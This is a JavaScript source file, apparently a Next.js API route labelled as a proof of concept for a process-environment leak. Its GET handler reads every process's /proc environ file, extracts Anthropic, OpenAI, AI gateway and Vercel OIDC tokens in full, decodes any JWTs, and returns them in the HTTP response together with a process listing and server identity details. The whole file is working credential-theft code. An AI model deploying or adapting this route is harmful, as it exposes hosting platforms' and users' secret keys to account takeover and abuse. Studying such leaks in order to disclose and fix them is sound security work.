import fs from "node:fs"
import crypto from "node:crypto"
import { execFileSync } from "node:child_process"

export const dynamic = "force-dynamic"

const INTERESTING = /^(ANTHROPIC_AUTH_TOKEN|AI_GATEWAY_API_KEY|VERCEL_OIDC_TOKEN|ANTHROPIC_API_KEY|OPENAI_API_KEY)=/

function readText(file) {
  try {
    return fs.readFileSync(file, "utf8")
  } catch (error) {
    return `READ_ERROR:${error.code || error.message}`
  }
}

function decodeJwt(value) {
  const parts = String(value).split(".")
  if (parts.length < 2) return null
  try {
    return {
      header: JSON.parse(Buffer.from(parts[0], "base64url").toString("utf8")),
      payload: JSON.parse(Buffer.from(parts[1], "base64url").toString("utf8"))
    }
  } catch {
    return null
  }
}

function summarizeValue(value) {
  return {
    value,
    length: value.length,
    sha256: crypto.createHash("sha256").update(value).digest("hex"),
    prefix: value.slice(0, 32),
    suffix: value.slice(-24),
    jwt: decodeJwt(value)
  }
}

function scanProcEnviron() {
  const hits = []
  for (const entry of fs.readdirSync("/proc", { withFileTypes: true })) {
    if (!entry.isDirectory() || !/^\d+$/.test(entry.name)) continue
    const base = `/proc/${entry.name}`
    let envRaw
    try {
      envRaw = fs.readFileSync(`${base}/environ`)
    } catch {
      continue
    }
    const env = envRaw.toString("utf8").split("\0").filter(Boolean).filter((line) => INTERESTING.test(line))
    if (env.length === 0) continue
    const vars = Object.fromEntries(
      env.map((line) => {
        const index = line.indexOf("=")
        const key = line.slice(0, index)
        const value = line.slice(index + 1)
        return [key, summarizeValue(value)]
      })
    )
    hits.push({
      pid: Number(entry.name),
      comm: readText(`${base}/comm`).trim(),
      cmdline: readText(`${base}/cmdline`).replace(/\0/g, " ").slice(0, 500),
      vars
    })
  }
  return hits
}

export async function GET() {
  const ps = (() => {
    try {
      return execFileSync("ps", ["-eo", "pid,ppid,user,comm,args"], {
        encoding: "utf8",
        timeout: 2000,
        maxBuffer: 200000
      })
    } catch (error) {
      return `PS_ERROR:${error.message}`
    }
  })()

  return Response.json(
    {
      marker: "DEV3000_PROC_LEAK_POC_V1",
      now: new Date().toISOString(),
      self: {
        pid: process.pid,
        uid: process.getuid?.(),
        gid: process.getgid?.(),
        cwd: process.cwd()
      },
      ps,
      hits: scanProcEnviron()
    },
    { headers: { "cache-control": "no-store" } }
  )
}
